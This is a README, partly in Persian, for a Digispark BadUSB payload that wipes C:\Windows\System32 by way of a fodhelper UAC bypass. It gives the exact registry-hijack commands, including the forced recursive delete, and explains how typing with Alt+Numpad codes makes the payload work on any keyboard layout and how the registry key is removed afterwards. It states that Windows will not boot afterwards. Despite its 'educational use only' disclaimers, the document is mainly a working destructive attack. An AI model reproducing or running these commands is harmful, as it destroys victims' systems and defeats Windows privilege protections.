# DeleteSystem32_AnyLanguage.ino

> ⛔ **DESTRUCTIVE — EDUCATIONAL USE ONLY. TEST ON A VM.**
> Deletes files in `C:\Windows\System32` **without any UAC prompt** via fodhelper bypass.
> Works on **any** keyboard language via Alt+Numpad ASCII codes.
> Windows will not boot afterwards.

پی‌لود دیجی‌اسپارک که با **بدون هیچ تأیید UAC** فایل‌های `System32` را پاک می‌کند — مستقل از زبان کیبورد، با **fodhelper bypass**.

---

## 🎯 کاری که انجام می‌دهد

از ۴ دستور در Run dialog (`Win+R`) استفاده می‌کند — همه با **Alt+Numpad ASCII codes** تایپ می‌شوند:

### مرحله ۱ — Hijack پروتکل ms-settings
```cmd
REG ADD "HKCU\SOFTWARE\CLASSES\MS-SETTINGS\SHELL\OPEN\COMMAND" /VE /D "CMD /C DEL /F /S /Q /A C:\WINDOWS\SYSTEM32\*.*" /F
```

### مرحله ۲ — DelegateExecute خالی
```cmd
REG ADD "HKCU\SOFTWARE\CLASSES\MS-SETTINGS\SHELL\OPEN\COMMAND" /V DELEGATEEXECUTE /D "" /F
```

### مرحله ۳ — اجرای fodhelper → بدون UAC
```cmd
FODHELPER.EXE
```
`fodhelper.exe` auto-elevate است؛ چون `ms-settings` را hijack کرده‌ایم، payload را با دسترسی ادمین اجرا می‌کند — **بدون پنجره‌ی UAC**.

### مرحله ۴ — Cleanup
بعد از ۸ ثانیه کلید `HKCU\SOFTWARE\CLASSES\MS-SETTINGS` پاک می‌شود.

---

## 🌍 چرا «AnyLanguage»؟

همه‌ی کاراکترها (شامل `"`، `\`، `*`، `/`) با Alt Code روی Numpad تایپ می‌شوند — مستقل از زبان کیبورد.

> ⚠️ **NumLock باید روشن باشد.**
> ⏱️ تایپ ~۱۴۰ کاراکتر طول می‌کشد (~۲۰ ثانیه برای هر دستور Run) — صبر کن تمام شود.

---

## ⚠️ محدودیت‌های bypass

- ممکن است روی **آخرین بیلدهای Windows 11** پچ شده باشد
- روی Windows 10 و اکثر Win11 کار می‌کند
- نیاز به کاربر لاگین‌شده دارد

---

## 🛡️ غیرفعال کردن اجرا

برای تست بدون اجرای payload، خط مرحله‌ی ۳ را کامنت کن:

```cpp
// runDlg("FODHELPER.EXE");   // ⛔ uncomment ONLY to execute payload
```

---

## 📚 فایل‌های مرتبط

- `DeleteSystem32/` — نسخه‌ی English-only
- `AdminCmd_AnyLanguage/` — پی‌لود غیرمخرب cmd ادمین (برای تست امن)
- `DIGIKEYBOARD_GUIDE.md` — راهنمای کامل DigiKeyboard

---

**فقط برای آموزش — استفاده‌ی غیرمجاز غیرقانونی است**
